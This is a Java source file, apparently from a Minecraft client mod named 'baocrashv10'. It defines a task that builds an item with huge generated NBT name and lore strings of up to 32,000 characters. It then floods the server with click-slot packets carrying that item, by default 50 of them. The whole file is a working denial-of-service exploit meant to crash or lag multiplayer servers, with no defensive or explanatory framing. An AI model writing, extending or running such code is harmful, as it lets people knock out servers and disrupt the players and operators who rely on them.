package com.baosmp.baocrashv10.tasks;

import com.baosmp.baocrashv10.helpers.PacketHelper;
import com.baosmp.baocrashv10.helpers.PatternHelper;
import it.unimi.dsi.fastutil.ints.Int2ObjectMaps;
import net.minecraft.client.MinecraftClient;
import net.minecraft.component.DataComponentTypes;
import net.minecraft.component.type.NbtComponent;
import net.minecraft.item.ItemStack;
import net.minecraft.item.Items;
import net.minecraft.nbt.NbtCompound;
import net.minecraft.nbt.NbtList;
import net.minecraft.nbt.NbtString;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.screen.slot.SlotActionType;

public class TaskMeta1 implements NetTask {

    private static final MinecraftClient mc = MinecraftClient.getInstance();

    @Override public String name() { return "Meta1"; }
    @Override public String description() { return "Deep metadata click [default/low]"; }
    @Override public String[] argNames() { return new String[]{"packets", "type"}; }

    @Override
    public void run(String[] args) {
        int packets = args.length > 0 ? Integer.parseInt(args[0]) : 50;
        String type = args.length > 1 ? args[1].toLowerCase() : "default";

        NbtCompound root = new NbtCompound();
        NbtList lore = new NbtList();

        String display;
        switch (type) {
            case "low" -> display = PatternHelper.cap(PatternHelper.generate(50, "BOOST1"), 2000);
            case "ef"  -> display = PatternHelper.cap(PatternHelper.generate(600, "BOOST1"), 8000);
            default    -> display = PatternHelper.cap(PatternHelper.generate(700, "BOOST1"), 32000);
        }
        for (int i = 0; i < 4; i++) lore.add(NbtString.of(display));
        NbtCompound displayTag = new NbtCompound();
        displayTag.put("Name", NbtString.of(display));
        displayTag.put("Lore", lore);
        root.put("display", displayTag);

        ItemStack stack = new ItemStack(Items.CHERRY_CHEST_BOAT);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(root));

        PacketHelper.onClient(() -> {
            if (mc.player == null) return;
            int syncId = mc.player.currentScreenHandler.syncId;
            int rev = mc.player.currentScreenHandler.getRevision();
            for (int i = 0; i < packets; i++) {
                PacketHelper.send(new ClickSlotC2SPacket(
                    syncId, rev, 1, 0, SlotActionType.THROW, stack, Int2ObjectMaps.emptyMap()));
            }
        });
    }
}